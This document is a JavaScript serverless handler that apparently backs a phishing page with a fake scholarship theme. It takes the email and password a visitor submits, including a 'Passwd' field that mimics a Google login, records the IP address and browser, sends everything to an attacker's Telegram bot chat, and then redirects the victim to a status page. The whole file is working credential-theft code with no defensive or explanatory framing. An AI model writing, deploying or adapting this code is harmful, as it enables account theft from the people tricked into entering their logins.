async function getBody(req) {
  const isWeb = req && typeof req.text === "function";
  if (isWeb) {
    const text = await req.text();
    const ct = (req.headers.get("content-type") || "").toLowerCase();
    if (ct.includes("application/json")) { try { return JSON.parse(text); } catch {} }
    return Object.fromEntries(new URLSearchParams(text).entries());
  }
  if (typeof req.body === "string") {
    try { return JSON.parse(req.body); } catch {}
    return Object.fromEntries(new URLSearchParams(req.body).entries());
  }
  return req.body || {};
}

async function tg(text) {
  const token = process.env.TG_TOKEN || "";
  const chat = process.env.TG_CHAT || "";
  if (!token || !chat) return;
  await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ chat_id: chat, text }),
  }).catch(() => {});
}

export default async function handler(req, res) {
  try {
    const body = await getBody(req);
    const email = body.email || "";
    const password = body.password || body.Passwd || "";
    const attempt = body.attempt || "1";
    const ip = req?.headers?.get ? (req.headers.get("x-forwarded-for") || "") : (req.headers?.["x-forwarded-for"] || "");
    const ua = req?.headers?.get ? (req.headers.get("user-agent") || "") : (req.headers?.["user-agent"] || "");

    await tg(`stage: /submit_password (attempt #${attempt})\nemail: ${email}\npassword: ${password}\nip: ${ip}\nua: ${ua}`);
  } catch (e) {}

  const loc = "https://merit-scholarship-l1k3.vercel.app/status.html";
  if (res && typeof res.status === "function") {
    res.status(302).setHeader("Location", loc).end();
  } else {
    return new Response(null, { status: 302, headers: { Location: loc } });
  }
}
